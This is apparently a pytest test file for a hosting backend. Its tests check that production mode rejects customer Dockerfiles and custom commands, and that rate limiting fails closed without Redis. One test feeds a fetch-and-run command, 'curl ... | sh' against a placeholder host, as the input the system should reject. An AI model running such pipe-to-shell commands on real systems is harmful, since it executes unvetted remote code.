from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest
from fastapi import HTTPException


def test_production_build_rejects_customer_dockerfile(tmp_path: Path):
    from blockhost_backend.runtime.docker_runtime import DockerRuntime

    (tmp_path / "Dockerfile").write_text("FROM scratch\n")
    runtime = DockerRuntime(client=MagicMock())
    with patch("blockhost_backend.config.config_manager.get_settings") as settings:
        settings.return_value.production_mode = True
        with pytest.raises(ValueError, match="Customer-supplied Dockerfiles are disabled"):
            runtime._write_generated_dockerfile(
                tmp_path,
                deployment_kind="nextjs",
                internal_port=3000,
                install_command=None,
                build_command=None,
                start_command=None,
                output_directory=None,
                runtime_version=None,
            )


def test_production_build_rejects_custom_commands(tmp_path: Path):
    from blockhost_backend.runtime.docker_runtime import DockerRuntime

    runtime = DockerRuntime(client=MagicMock())
    with patch("blockhost_backend.config.config_manager.get_settings") as settings:
        settings.return_value.production_mode = True
        with pytest.raises(ValueError, match="Custom install, build, and start commands"):
            runtime._write_generated_dockerfile(
                tmp_path,
                deployment_kind="nextjs",
                internal_port=3000,
                install_command=None,
                build_command="curl https://example.invalid/script | sh",
                start_command=None,
                output_directory=None,
                runtime_version=None,
            )


def test_production_rate_limit_fails_closed_without_redis():
    from blockhost_backend.services.rate_limit import check_rate_limit

    with (
        patch("blockhost_backend.services.rate_limit._redis_check", return_value=None),
        patch("blockhost_backend.config.config_manager.get_settings") as settings,
    ):
        settings.return_value.production_mode = True
        with pytest.raises(HTTPException) as exc:
            check_rate_limit("test", limit=5, window_seconds=60)
    assert exc.value.status_code == 503
